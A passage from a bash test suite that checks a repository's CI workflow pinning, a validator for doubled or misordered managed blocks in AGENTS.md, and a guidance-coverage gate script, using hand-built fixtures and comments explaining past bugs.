        if got=$(yaml_field "$wf" "$path" 2>/dev/null) && [[ "$got" == "$want" ]]; then
            pass "bump workflow: $path is $want"
        else
            fail "bump workflow: $path should be '$want', got '${got:-nothing}'"
        fi
    done

    # No pull_request trigger, so this job can never publish a required status
    # context — the whole reason a concurrency group is safe here.
    if yaml_field "$wf" "on.pull_request" >/dev/null 2>&1; then
        fail "bump workflow: it now has a pull_request trigger, so its concurrency group can cancel a run that publishes a status context — read the AGENTS.md rule about required checks before keeping both"
    else
        pass "bump workflow: no pull_request trigger, so no status context a cancelled run could poison"
    fi

    # N6 regression, on a constructed fixture rather than the real file,
    # since the real file has only the one job: a `prep` job ahead of `bump`
    # carries BOTH decoys — a tag-pinned `uses:` and a fetch-depth: 0
    # checkout of the registry — while `bump`'s own step is pinned and its
    # registry checkout is default depth. Scoped to `bump`, neither decoy may
    # reach either assertion: the pin scan must see only bump's step, and the
    # registry depth must read bump's own "-" rather than prep's "0".
    local decoy_wf="$TEST_DIR/two-job-bump-workflow.yml"
    cat > "$decoy_wf" <<'YAML'
on: schedule
jobs:
  prep:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          repository: Adam-S-Daniel/adam-agentskills
          fetch-depth: 0
  bump:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4.3.1
        with:
          repository: Adam-S-Daniel/adam-agentskills
YAML
    local decoy_steps="$TEST_DIR/two-job-bump-steps.txt"
    if ! workflow_steps "$decoy_wf" bump > "$decoy_steps" 2>/dev/null; then
        fail "bump workflow: N6 two-job fixture failed to parse"
    else
        local decoy_uses decoy_unpinned=""
        while read -r decoy_uses _ _; do
            [[ "$decoy_uses" == "-" ]] && continue
            if [[ ! "$decoy_uses" =~ ^[^@[:space:]]+@v[0-9]+\.[0-9]+\.[0-9]+$ ]]; then
                decoy_unpinned="${decoy_unpinned:+$decoy_unpinned, }$decoy_uses"
            fi
        done < "$decoy_steps"
        local decoy_depth
        decoy_depth=$(awk '$2 == "Adam-S-Daniel/adam-agentskills" { print $3 }' "$decoy_steps")
        if [[ -z "$decoy_unpinned" && "$decoy_depth" != "0" ]]; then
            pass "bump workflow: N6 the pin and fetch-depth assertions scoped to 'bump' do not read an earlier job's steps"
        else
            fail "bump workflow: N6 scoped to 'bump' the fixture should report no unpinned uses and bump's own default-depth checkout — got unpinned='${decoy_unpinned:-none}' depth='${decoy_depth:-none}'"
        fi
    fi
}

# ── Test 7f: check-agents-md.sh catches a doubled managed block ───────────
#
# THE BUG THIS PINS. AGENTS.md carried two managed blocks — two, sometimes
# contradictory, copies of the skills-ecosystem rule — from c86465f through
# 7b87581, because something split it on the first OCCURRENCE of the marker
# substring instead of the marker LINE, and the managed block's own BEGIN
# header quotes the marker verbatim (`DO NOT EDIT ABOVE "## Repo-specific
# additions"`). CI's staleness check (diff against build-agents-md.sh output)
# never caught it: the doubled file is a FIXED POINT of the regen recipe, so
# it kept regenerating to itself. check-agents-md.sh is the structural check
# that can tell the difference — these fixtures are built by hand rather than
# through sync.sh/build-agents-md.sh, so each one isolates a single way the
# structure can go wrong without needing a mock repo to produce it.
test_check_agents_md() {
    echo ""
    echo "=== Test: check-agents-md.sh (structural AGENTS.md validator) ==="

    local script="$REPO_ROOT/scripts/check-agents-md.sh"
    local fixture out exit_code

    # -- a well-formed file passes --
    fixture="$TEST_DIR/check-agents-md-wellformed.md"
    cat > "$fixture" <<'EOF'
<!-- BEGIN MANAGED SECTION — DO NOT EDIT ABOVE "## Repo-specific additions" -->
> **Managed by [`_agent-guidance`].**
some managed content
<!-- END MANAGED SECTION -->
## Repo-specific additions
some repo-specific text
EOF
    out="$TEST_DIR/check-agents-md-wellformed.out"
    exit_code=0
    "$script" "$fixture" > "$out" 2>&1 || exit_code=$?
    if [[ $exit_code -eq 0 ]]; then
        pass "check-agents-md: a well-formed file passes"
    else
        fail "check-agents-md: a well-formed file passes — exit $exit_code: $(cat "$out")"
    fi

    # -- two full managed blocks fails --
    fixture="$TEST_DIR/check-agents-md-doubled.md"
    cat > "$fixture" <<'EOF'
<!-- BEGIN MANAGED SECTION — DO NOT EDIT ABOVE "## Repo-specific additions" -->
> **Managed by [`_agent-guidance`].**
fresh managed content
<!-- END MANAGED SECTION -->
<!-- BEGIN MANAGED SECTION — DO NOT EDIT ABOVE "## Repo-specific additions" -->
> **Managed by [`_agent-guidance`].**
stale managed content
<!-- END MANAGED SECTION -->
## Repo-specific additions
some repo-specific text
EOF
    out="$TEST_DIR/check-agents-md-doubled.out"
    exit_code=0
    "$script" "$fixture" > "$out" 2>&1 || exit_code=$?
    if [[ $exit_code -eq 1 ]]; then
        pass "check-agents-md: a file with two managed blocks fails"
    else
        fail "check-agents-md: a file with two managed blocks fails — exit $exit_code: $(cat "$out")"
    fi

    # -- the truncated BEGIN-header fragment fails, and is named by name --
    # This is the actual shape the c86465f corruption left behind: one BEGIN
    # (the first-occurrence split anchored ON the header, so it was consumed
    # into the "preserved" tail rather than duplicated itself), two ENDs and
    # two "Managed by"s (one pair per block), and the header's own closing
    # `" -->` stranded on a line that otherwise starts exactly like the real
    # marker.
    fixture="$TEST_DIR/check-agents-md-fingerprint.md"
    cat > "$fixture" <<'EOF'
<!-- BEGIN MANAGED SECTION — DO NOT EDIT ABOVE "## Repo-specific additions" -->
> **Managed by [`_agent-guidance`].**
new managed content
<!-- END MANAGED SECTION -->
## Repo-specific additions" -->
> **Managed by [`_agent-guidance`].**
old repo-specific text
<!-- END MANAGED SECTION -->
## Repo-specific additions
new repo-specific text
EOF
    out="$TEST_DIR/check-agents-md-fingerprint.out"
    exit_code=0
    "$script" "$fixture" > "$out" 2>&1 || exit_code=$?
    if [[ $exit_code -eq 1 ]]; then
        pass "check-agents-md: the truncated fragment line fails"
    else
        fail "check-agents-md: the truncated fragment line fails — exit $exit_code: $(cat "$out")"
    fi
    assert_contains "$out" "truncated-header fingerprint" \
        "check-agents-md: the truncated-fragment failure names the fingerprint by name"

    # -- zero markers fails --
    fixture="$TEST_DIR/check-agents-md-empty.md"
    cat > "$fixture" <<'EOF'
Just some prose. No managed section, no marker, nothing to preserve.
EOF
    out="$TEST_DIR/check-agents-md-empty.out"
    exit_code=0
    "$script" "$fixture" > "$out" 2>&1 || exit_code=$?
    if [[ $exit_code -eq 1 ]]; then
        pass "check-agents-md: a file with zero markers fails"
    else
        fail "check-agents-md: a file with zero markers fails — exit $exit_code: $(cat "$out")"
    fi

    # -- out-of-order markers fails --
    # One of each marker, so invariants 1-4 all read "exactly one" — only
    # invariant 6 (ordering) can catch this, which is the point: it proves
    # the ordering check does independent work rather than only ever firing
    # alongside a count failure.
    fixture="$TEST_DIR/check-agents-md-outoforder.md"
    cat > "$fixture" <<'EOF'
<!-- BEGIN MANAGED SECTION -->
> **Managed by [`_agent-guidance`].**
## Repo-specific additions
some repo-specific text
<!-- END MANAGED SECTION -->
EOF
    out="$TEST_DIR/check-agents-md-outoforder.out"
    exit_code=0
    "$script" "$fixture" > "$out" 2>&1 || exit_code=$?
    if [[ $exit_code -eq 1 ]]; then
        pass "check-agents-md: out-of-order markers fail"
    else
        fail "check-agents-md: out-of-order markers fail — exit $exit_code: $(cat "$out")"
    fi
    assert_contains "$out" "out of order" \
        "check-agents-md: the out-of-order failure names it as an ordering problem"
}

# ── Test: build-contributor-rules.js (ADR 0043 contributor file) ──
test_contributor_rules() {
    echo ""
    echo "=== Test: build-contributor-rules.js (contributor half of base.md) ==="
    if [[ ! -d "$REPO_ROOT/node_modules/yaml" || ! -d "$REPO_ROOT/node_modules/markdown-it" ]]; then
        fail "contributor rules: node_modules/yaml or node_modules/markdown-it is missing — run \`npm ci\` first"
        return
    fi
    local out="$TEST_DIR/contributor-rules-tap.txt" rc=0
    # NEVER pipe this: a pipe's exit status belongs to its last command.
    node --test --test-reporter=tap "$REPO_ROOT/test/test-contributor-rules.js" > "$out" 2>&1 || rc=$?
    local pass_n fail_n
    pass_n=$(grep -oE '^# pass [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    fail_n=$(grep -oE '^# fail [0-9]+' "$out" | tail -1 | grep -oE '[0-9]+' || true)
    # 7 is the suite's actual count; a deleted test fails here.
    if [[ "$rc" -eq 0 && "$fail_n" == "0" && -n "$pass_n" && "$pass_n" -ge 7 ]]; then
        pass "contributor rules: node:test suite is green ($pass_n passed)"
    else
        fail "contributor rules: node:test suite — exit $rc, pass=${pass_n:-?}, fail=${fail_n:-?} (need rc=0, fail=0, pass>=7): $(tail -20 "$out" | tr '\n' ' ')"
    fi
    local facts="$TEST_DIR/contributor-rules-step.txt"
    if workflow_step_by_run "$REPO_ROOT/.github/workflows/ci.yml" "build-contributor-rules.js --check" checks > "$facts" 2>/dev/null \
            && grep -qxF -- "found" "$facts" && grep -qxF -- "if -" "$facts"; then
        pass "contributor rules: ci.yml's checks job runs the staleness check unconditionally"
    else
        fail "contributor rules: ci.yml's checks job should run node scripts/build-contributor-rules.js --check with no if: — got: $(tr '\n' ' ' < "$facts" 2>/dev/null)"
    fi
}

# ── Test: check-guidance-coverage.js (section manifest graduation gate) ──
#
# agents-md/eval-coverage.yml is the join between a `##` heading in the
# guidance source (which gets reworded on its own schedule) and an eval
# fixture in skills-evals (named by a stable id). This pins both directions
# of that join against small fixture trees under $TEST_DIR, entirely apart
# from the real agents-md/ tree, so a fixture never has to be reconciled
# against this repo's own manifest as it grows.
test_check_guidance_coverage() {
    echo ""
    echo "=== Test: check-guidance-coverage.js (section manifest graduation gate) ==="

    local script="$REPO_ROOT/scripts/check-guidance-coverage.js"

    # Same "no silent skip" posture as test_check_cron_coverage: a gate that
    # quietly does not run is exactly what this suite exists to catch. CI
    # installs both deps with `npm ci`.
    if [[ ! -d "$REPO_ROOT/node_modules/yaml" || ! -d "$REPO_ROOT/node_modules/markdown-it" ]]; then
        fail "guidance coverage: node_modules/yaml or node_modules/markdown-it is missing — run \`npm ci\` first"
        return
    fi

    local root="$TEST_DIR/guidance"
    rm -rf "$root"

    # Writes a minimal guidance tree: $1 = fixture name, $2 = base.md body,
    # $3 = eval-coverage.yml body.
    guidance_fixture() {
        local dir="$root/$1"
        rm -rf "$dir"
        mkdir -p "$dir/agents-md/sections"
        printf '%s' "$2" > "$dir/agents-md/base.md"
        printf '%s' "$3" > "$dir/agents-md/eval-coverage.yml"
    }

    # <fixture> <expected-exit> <expected-substring> <label> [extra script args...]
    assert_guidance() {
        local fixture="$1" want_exit="$2" want_substr="$3" label="$4"
        shift 4
        local out rc=0
        out=$(node "$script" --repo-root "$root/$fixture" "$@" 2>&1) || rc=$?
        if [[ "$rc" == "$want_exit" ]] && grep -qF -- "$want_substr" <<<"$out"; then
            pass "$label"
        else
            fail "$label — expected exit $want_exit containing '$want_substr'; got exit $rc: $(echo "$out" | tr '\n' ' ')"
        fi
    }

    # 1. A heading with no manifest row at all — the graduation gate's main
    #    job. Also plants a `## ` INSIDE A FENCED BLOCK between the two real
    #    headings, which a line-scanner would miscount as a third heading; a
    #    real parser must not be fooled by it (case 5 from the issue) — if it
    #    were, this fixture would report TWO missing rows instead of one.
    guidance_fixture no_row \
'## Heading One
text

```
## fake heading inside a fence
```

## Heading Two
more text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 12
'
    assert_guidance no_row 1 'heading "Heading Two"' \
        "guidance coverage: a heading with no row fails, naming it"
    # The load-bearing negative half: a line-scanner would ALSO report the
    # fenced "## fake heading inside a fence" as missing a row, which still
    # exits 1 and still mentions "Heading Two" — so those two assertions
    # alone cannot tell a real parser from a naive one. This can: it fails if
    # the fenced text is ever reported as a heading of its own. Proven to
    # have teeth by mutation: swapping the real markdown-it token walk for a
    # `/^##\s+/` line-regex (the naive scanner base.md's own fenced blocks
    # would defeat) makes exactly this assertion fail, while every other
    # assertion in this test still passes.
    local out_no_row
    out_no_row=$(node "$script" --repo-root "$root/no_row" 2>&1) || true
    if grep -qF -- 'fake heading inside a fence' <<<"$out_no_row"; then
        fail "guidance coverage: the fenced-block '## ' is not mistaken for a heading"
    else
        pass "guidance coverage: the fenced-block '## ' is not mistaken for a heading"
    fi

    # 2. A stale row: the manifest's heading text no longer exists anywhere
    #    in the source (it was reworded and the row was not updated). Must
    #    name the row AND offer the nearest current heading as the likely
    #    rename target.
    guidance_fixture stale \
'## Heading One Renamed
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 12
'
    assert_guidance stale 1 'is stale' \
        "guidance coverage: a stale row (reworded heading) fails"
    assert_guidance stale 1 'nearest current heading is "Heading One Renamed"' \
        "guidance coverage: a stale row's failure names the nearest current heading as the rename hint"

    # 3. A `covered` row naming a fixture that does not exist under
    #    --skills-evals. Also proves the flag is genuinely OPTIONAL: with it
    #    omitted, the same manifest must not fail on the fixture's existence
    #    (only a "not verified" note), so this checks both directions.
    guidance_fixture covered_missing_fixture \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: covered
  fixture: evals/guidance/heading-one/
  bytes: 12
'
    mkdir -p "$TEST_DIR/skills-evals-empty"
    assert_guidance covered_missing_fixture 1 \
        'does not exist under --skills-evals' \
        "guidance coverage: a covered row whose fixture is missing under --skills-evals fails" \
        --skills-evals "$TEST_DIR/skills-evals-empty"
    assert_guidance covered_missing_fixture 0 'fixture paths not verified' \
        "guidance coverage: without --skills-evals, a covered row is not checked for fixture existence, only noted"

    # 4. A `skipped` row with no `reason`.
    guidance_fixture skipped_no_reason \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: skipped
  since: "2026-01-01"
  bytes: 12
'
    assert_guidance skipped_no_reason 1 "is status: skipped but has no 'reason'" \
        "guidance coverage: a skipped row with no reason fails"

    # 4b. A `skipped` row with a `reason` but no `since` — the sibling
    #     requirement, checked independently so one field's presence cannot
    #     mask the other's absence.
    guidance_fixture skipped_no_since \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: skipped
  reason: deliberately not covered, for this test fixture
  bytes: 12
'
    assert_guidance skipped_no_since 1 "is status: skipped but has no 'since'" \
        "guidance coverage: a skipped row with no since date fails"

    # 4c. A row with no `audience` (ADR 0043). build-contributor-rules.js
    #     decides from this field alone what ships to every consumer repo, so
    #     a missing or misspelled value fails here rather than defaulting.
    guidance_fixture no_audience \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  status: gap
  bytes: 19
'
    assert_guidance no_audience 1 'has audience "undefined", expected contributor or owner' \
        "guidance coverage: a row with no audience fails"
    guidance_fixture bad_audience \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: everyone
  status: gap
  bytes: 19
'
    assert_guidance bad_audience 1 'has audience "everyone", expected contributor or owner' \
        "guidance coverage: a row with an unknown audience fails"

    # 6. Zero headings anywhere — refused (exit 2), never a silent pass. Per
    #    the fleet's own convention, a gate that finds nothing must not read
    #    the same as a gate that found nothing wrong.
    guidance_fixture zero_headings \
'no headings in this file at all
' \
'[]
'
    assert_guidance zero_headings 2 "found zero '##' headings" \
        "guidance coverage: zero headings anywhere is refused, not a pass"

    # 7. A clean, well-formed tree: exit 0, gap/skipped/covered counts
    #    printed. Two rows (one gap, one skipped) so the count line proves it
    #    is not hardcoding "0 skipped".
    guidance_fixture clean \
'## Heading One
text

## Heading Two
more text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 21

- id: heading-two
  heading: Heading Two
  file: agents-md/base.md
  audience: owner
  status: skipped
  reason: deliberately not covered, for this test fixture
  since: "2026-01-01"
  bytes: 25
'
    assert_guidance clean 0 '1 gap · 1 skipped · 0 covered' \
        "guidance coverage: a clean tree passes and prints the gap/skipped/covered counts"

    # 8. --write-bytes then --check-bytes round-trips. Seed a row with a
    #    deliberately WRONG byte count, prove --check-bytes catches it, then
    #    prove --write-bytes fixes it and --check-bytes then passes.
    guidance_fixture bytes_roundtrip \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 999999
'
    assert_guidance bytes_roundtrip 1 'run with --write-bytes to refresh it' \
        "guidance coverage: --check-bytes catches a stale byte count" \
        --check-bytes
    node "$script" --repo-root "$root/bytes_roundtrip" --write-bytes >/dev/null 2>&1 || true
    assert_guidance bytes_roundtrip 0 '1 gap · 0 skipped · 0 covered' \
        "guidance coverage: --write-bytes then --check-bytes round-trips clean" \
        --check-bytes

    # 9. --format json carries id, status and bytes for every row.
    local json_out
    json_out=$(node "$script" --repo-root "$root/clean" --format json 2>&1) || true
    if grep -qF -- '"id": "heading-one"' <<<"$json_out" \
        && grep -qF -- '"id": "heading-two"' <<<"$json_out" \
        && grep -qF -- '"status": "gap"' <<<"$json_out" \
        && grep -qF -- '"status": "skipped"' <<<"$json_out" \
        && grep -qF -- '"bytes": 21' <<<"$json_out"; then
        pass "guidance coverage: --format json carries id/status/bytes for every row"
    else
        fail "guidance coverage: --format json carries id/status/bytes for every row — got: $(echo "$json_out" | tr '\n' ' ')"
    fi

    # 9b. --format json's bytes field is RECOMPUTED, not an echo of the
    #     manifest's stored value — the "clean" fixture above happens to
    #     store already-correct bytes for both its rows, which cannot tell a
    #     recomputed value from an echoed one. This fixture stores a
    #     deliberately wrong value (555) whose real extent is 26; the JSON
    #     output must show 26, never 555.
    guidance_fixture bytes_recompute_json \
'## Only Heading
some text
' \
'- id: only-heading
  heading: Only Heading
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 555
'
    local recompute_json_out
    recompute_json_out=$(node "$script" --repo-root "$root/bytes_recompute_json" --format json 2>&1) || true
    if grep -qF -- '"bytes": 26' <<<"$recompute_json_out" \
        && ! grep -qF -- '"bytes": 555' <<<"$recompute_json_out"; then
        pass "guidance coverage: --format json's bytes field is recomputed, not echoed from the manifest"
    else
        fail "guidance coverage: --format json's bytes field is recomputed, not echoed from the manifest — got: $(echo "$recompute_json_out" | tr '\n' ' ')"
    fi

    # 10. --format json must emit ONLY parseable JSON on stdout. RED before
    #     this fix: the "fixture paths not verified" note (item 13 below makes
    #     it unconditional, so it always fires here) and the trailing
    #     "N gap · N skipped · N covered" summary shared stdout with the JSON
    #     payload, so `node ... --format json | jq .` failed with "Extra
    #     data" — captured here by parsing STDOUT ALONE (stderr discarded).
    local json_stdout_rc=0
    node "$script" --repo-root "$root/clean" --format json >"$TEST_DIR/json_stdout.txt" 2>/dev/null || json_stdout_rc=$?
    if [[ "$json_stdout_rc" == 0 ]] \
        && node -e 'JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"))' "$TEST_DIR/json_stdout.txt" >/dev/null 2>&1; then
        pass "guidance coverage: --format json emits only parseable JSON on stdout (notes/summary go to stderr)"
    else
        fail "guidance coverage: --format json emits only parseable JSON on stdout — exit $json_stdout_rc, stdout was: $(tr '\n' ' ' <"$TEST_DIR/json_stdout.txt")"
    fi

    # 10b. --format json's payload must survive being piped through ANOTHER
    #      process, not just redirected to a file. RED before this fix:
    #      `console.log(JSON.stringify(...))` followed by `process.exit(0)`
    #      races Node's async pipe write — on a pipe (never a regular file,
    #      which writes synchronously) a write larger than the kernel's
    #      64 KiB pipe buffer is queued and `process.exit()` abandons it
    #      mid-flight. Measured: a 3000-row manifest piped through `cat`
    #      truncates at exactly 65536 bytes and fails to parse; the same
    #      payload written to a file (test 10 above) is unaffected, which is
    #      why that test alone cannot catch this. The real guidance tree is
    #      only ~7 KB today (latent), so this fixture generates enough rows
    #      to force the truncation deterministically.
    guidance_fixture_big() {
        local dir="$root/big_json"
        rm -rf "$dir"
        mkdir -p "$dir/agents-md/sections"
        local base="" manifest="" i
        for ((i = 1; i <= 3000; i++)); do
            base+="## Heading $i
text $i

"
            manifest+="- id: heading-$i
  heading: Heading $i
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 0

"
        done
        printf '%s' "$base" > "$dir/agents-md/base.md"
        printf '%s' "$manifest" > "$dir/agents-md/eval-coverage.yml"
    }
    guidance_fixture_big
    unset -f guidance_fixture_big
    node "$script" --repo-root "$root/big_json" --format json 2>/dev/null | cat >"$TEST_DIR/big_json_stdout.txt"
    if node -e 'JSON.parse(require("fs").readFileSync(process.argv[1], "utf8"))' "$TEST_DIR/big_json_stdout.txt" >/dev/null 2>&1; then
        pass "guidance coverage: a large --format json payload survives being piped through another process"
    else
        fail "guidance coverage: a large --format json payload survives being piped through another process — got $(wc -c <"$TEST_DIR/big_json_stdout.txt") bytes, failed to parse"
    fi

    # 11. A null manifest row (a bare `-` list entry) must not crash the
    #     second validation loop with an unhandled TypeError — it is a
    #     documented "malformed row" diagnostic, exit 1, same as any other
    #     structurally invalid row.
    guidance_fixture null_row \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 12

-
'
    local null_row_out null_row_rc=0
    null_row_out=$(node "$script" --repo-root "$root/null_row" 2>&1) || null_row_rc=$?
    if [[ "$null_row_rc" == 1 ]] \
        && grep -qF -- "missing a non-empty 'id'" <<<"$null_row_out" \
        && ! grep -qF -- "TypeError" <<<"$null_row_out"; then
        pass "guidance coverage: a null manifest row (bare '-') is a diagnosed exit 1, not a crash"
    else
        fail "guidance coverage: a null manifest row (bare '-') is a diagnosed exit 1, not a crash — got exit $null_row_rc: $(echo "$null_row_out" | tr '\n' ' ')"
    fi
    # Same fixture, --format json: the row-echo loop iterates the same
    # malformed list and must not crash on `.id` either.
    local null_row_json_out null_row_json_rc=0
    null_row_json_out=$(node "$script" --repo-root "$root/null_row" --format json 2>&1) || null_row_json_rc=$?
    if [[ "$null_row_json_rc" == 1 ]] && ! grep -qF -- "TypeError" <<<"$null_row_json_out"; then
        pass "guidance coverage: a null manifest row does not crash --format json either"
    else
        fail "guidance coverage: a null manifest row does not crash --format json either — got exit $null_row_json_rc: $(echo "$null_row_json_out" | tr '\n' ' ')"
    fi

    # 11a. A TRUTHY non-object row (`- oops`, a bare YAML scalar string) is
    #      falsy-proof but not type-proof: `!row` and `rows.filter(Boolean)`
    #      both treat the string "oops" as an ordinary row, since a non-empty
    #      string is truthy. RED before this fix: the --format json row-echo
    #      loop let it through, and `row.id`/`row.heading`/`row.file`/
    #      `row.status` on a string are all `undefined`, which
    #      `JSON.stringify` DROPS from the object — so the malformed row
    #      showed up in the output array as an entry with those keys
    #      silently missing (id is the census join key) rather than being
    #      excluded. Every emitted object still carries a hardcoded
    #      `"subject": "guidance"`, well-formed or not, so counting that
    #      string's occurrences counts the emitted entries directly.
    guidance_fixture truthy_non_object_row \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 12

- oops
'
    local truthy_json_out truthy_subject_count
    truthy_json_out=$(node "$script" --repo-root "$root/truthy_non_object_row" --format json 2>/dev/null) || true
    truthy_subject_count=$(grep -cF -- '"subject": "guidance"' <<<"$truthy_json_out") || true
    if [[ "$truthy_subject_count" == 1 ]]; then
        pass "guidance coverage: --format json excludes a truthy non-object row instead of emitting an entry with dropped keys"
    else
        fail "guidance coverage: --format json excludes a truthy non-object row instead of emitting an entry with dropped keys — got $truthy_subject_count entries: $(echo "$truthy_json_out" | tr '\n' ' ')"
    fi

    # 11b. --write-bytes must refresh bytes UNCONDITIONALLY (write-wins
    #      precedence, as at 9dc9a99) even when another row's error (here: an
    #      un-rowed heading) makes the overall run exit 1. RED before this
    #      fix: gating the write on `errors.length === 0` silently declined
    #      to write whenever ANY other error existed, which regressed
    #      documented behavior (AGENTS.md and the manifest header both say
    #      --write-bytes is the unconditional fix for byte drift) and, with
    #      --check-bytes also passed, reported the drift and told the user to
    #      run the very flag they had just run.
    guidance_fixture write_bytes_despite_other_errors \
'## Heading One
text

## Heading Two
more text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 999999
'
    local wbde_out wbde_rc=0 wbde_manifest
    wbde_out=$(node "$script" --repo-root "$root/write_bytes_despite_other_errors" --write-bytes 2>&1) || wbde_rc=$?
    wbde_manifest=$(cat "$root/write_bytes_despite_other_errors/agents-md/eval-coverage.yml")
    if [[ "$wbde_rc" == 1 ]] \
        && grep -qF -- 'heading "Heading Two"' <<<"$wbde_out" \
        && ! grep -qF -- 'bytes: 999999' <<<"$wbde_manifest"; then
        pass "guidance coverage: --write-bytes refreshes bytes unconditionally even when another row's error makes the run exit 1"
    else
        fail "guidance coverage: --write-bytes refreshes bytes unconditionally even when another row's error makes the run exit 1 — got exit $wbde_rc, out: $(echo "$wbde_out" | tr '\n' ' '), manifest: $(echo "$wbde_manifest" | tr '\n' ' ')"
    fi

    # 12. --write-bytes on a non-mapping list item (`- oops`) must report the
    #     malformed entry and exit 1, never crash with `item.get is not a
    #     function`.
    guidance_fixture malformed_write_bytes \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 12

- oops
'
    local wb_out wb_rc=0
    wb_out=$(node "$script" --repo-root "$root/malformed_write_bytes" --write-bytes 2>&1) || wb_rc=$?
    if [[ "$wb_rc" == 1 ]] \
        && grep -qF -- "missing a non-empty 'id'" <<<"$wb_out" \
        && ! grep -qF -- "item.get is not a function" <<<"$wb_out"; then
        pass "guidance coverage: --write-bytes on a non-mapping list item is a diagnosed exit 1, not a crash"
    else
        fail "guidance coverage: --write-bytes on a non-mapping list item is a diagnosed exit 1, not a crash — got exit $wb_rc: $(echo "$wb_out" | tr '\n' ' ')"
    fi
    # 12b. The assertion above alone cannot tell whether writeBytes() actually
    #      RAN — gating the whole call on `errors.length === 0` made it pass
    #      by skipping writeBytes() entirely (the "oops" row's own missing-id
    #      error was already enough to satisfy it), so heading-one's stale
    #      bytes never got refreshed. Prove entry into writeBytes() directly:
    #      re-run with --check-bytes and confirm heading-one is no longer
    #      reported as stale.
    local wb_recheck_out wb_recheck_rc=0
    wb_recheck_out=$(node "$script" --repo-root "$root/malformed_write_bytes" --check-bytes 2>&1) || wb_recheck_rc=$?
    if ! grep -qF -- 'row "heading-one" has bytes' <<<"$wb_recheck_out"; then
        pass "guidance coverage: --write-bytes on a tree with a malformed row still refreshes the well-formed row's bytes (proves writeBytes() ran)"
    else
        fail "guidance coverage: --write-bytes on a tree with a malformed row still refreshes the well-formed row's bytes — got: $(echo "$wb_recheck_out" | tr '\n' ' ')"
    fi

    # 13. The "fixture paths not verified" note is a property of the RUN (was
    #     --skills-evals given), not of each covered row — print exactly once
    #     when the flag is absent, whether zero or several rows are covered.
    #     RED before this fix: nested inside the per-row `covered` branch, it
    #     never printed on a tree with zero covered rows (the real tree
    #     today) and printed once PER covered row otherwise.
    guidance_fixture two_covered \
'## Heading One
text

## Heading Two
more text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: covered
  fixture: evals/guidance/heading-one/
  bytes: 21

- id: heading-two
  heading: Heading Two
  file: agents-md/base.md
  audience: owner
  status: covered
  fixture: evals/guidance/heading-two/
  bytes: 25
'
    local note_zero_covered note_two_covered count_zero count_two
    note_zero_covered=$(node "$script" --repo-root "$root/clean" 2>&1) || true
    note_two_covered=$(node "$script" --repo-root "$root/two_covered" 2>&1) || true
    count_zero=$(grep -cF -- "fixture paths not verified" <<<"$note_zero_covered") || true
    count_two=$(grep -cF -- "fixture paths not verified" <<<"$note_two_covered") || true
    if [[ "$count_zero" == 1 ]]; then
        pass "guidance coverage: fixture-not-verified note prints exactly once with zero covered rows"
    else
        fail "guidance coverage: fixture-not-verified note prints exactly once with zero covered rows — got $count_zero occurrence(s)"
    fi
    if [[ "$count_two" == 1 ]]; then
        pass "guidance coverage: fixture-not-verified note prints exactly once with two covered rows"
    else
        fail "guidance coverage: fixture-not-verified note prints exactly once with two covered rows — got $count_two occurrence(s)"
    fi

    # 14. Two code paths the gate depends on had no test: the
    #     agents-md/sections/*.md walk (every other fixture leaves that
    #     directory empty; 7 real base.md rows depend on it) and the POSITIVE
    #     --skills-evals path, where a covered row's fixture directory
    #     actually exists (every other covered-row test used a MISSING
    #     fixture). One fixture exercises both together.
    guidance_fixture sections_and_covered \
'## Heading One
text
' \
'- id: heading-one
  heading: Heading One
  file: agents-md/base.md
  audience: owner
  status: gap
  bytes: 15

- id: section-heading
  heading: Section Heading
  file: agents-md/sections/extra.md
  audience: owner
  status: covered
  fixture: evals/guidance/section-heading/
  bytes: 16
'
    printf '%s' '## Section Heading
section text
' > "$root/sections_and_covered/agents-md/sections/extra.md"
    local skills_evals_real="$TEST_DIR/skills-evals-real"
    mkdir -p "$skills_evals_real/evals/guidance/section-heading"
    assert_guidance sections_and_covered 0 '1 gap · 0 skipped · 1 covered' \
        "guidance coverage: the agents-md/sections/*.md walk plus a real, existing --skills-evals fixture pass together" \
        --skills-evals "$skills_evals_real"

    # 15. arg() must reject a value that starts with "--" instead of
    #     silently consuming it as the flag's value. RED before this fix:
    #     `--skills-evals --check-bytes` silently used the literal path
    #     "--check-bytes" — a string that resolves to a nonexistent
    #     directory but is never checked against a fixture in the "clean"
    #     fixture (it has no `covered` rows), and `flag("check-bytes")`
    #     still found the literal "--check-bytes" token elsewhere in argv and
    #     read it as set. Measured pre-fix behavior was neither a crash nor a
    #     bytes-mismatch: it was a SILENT exit 0, printing the normal
    #     "1 gap · 1 skipped · 0 covered" summary as if both flags had been
    #     honored.
    local badarg_out badarg_rc=0
    badarg_out=$(node "$script" --repo-root "$root/clean" --skills-evals --check-bytes 2>&1) || badarg_rc=$?
    if [[ "$badarg_rc" == 2 ]] \
